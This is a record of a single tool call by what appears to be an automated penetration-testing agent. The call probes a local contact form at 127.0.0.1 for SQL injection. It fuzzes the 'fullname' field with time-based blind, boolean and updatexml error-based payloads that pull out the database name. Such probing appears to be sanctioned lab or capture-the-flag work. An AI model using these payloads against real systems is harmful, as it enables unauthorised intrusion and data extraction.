# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"时间盲注与 updatexml 报错注入判别","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"alice@example.com","fullname":"{{params(p)}}","message":"test message","phone":"1234567890","subject":"Hello","submit":""},"fuzztag":true,"max-body-size":800,"max-requests":10,"method":"POST","regexp-match":"(XPATH|~|Fatal error|syntax|RLIKE|SELECT)","timeout":20,"url":"http://127.0.0.1:32979/send.php","variables":{"p":["Alice' AND SLEEP(3)-- -","Alice' AND 1=1-- -","Alice' AND 1=2-- -","Alice' AND updatexml(1,concat(0x7e,(SELECT database())),1)-- -"]}},"identifier":"sqli_time_error_probe"}
```

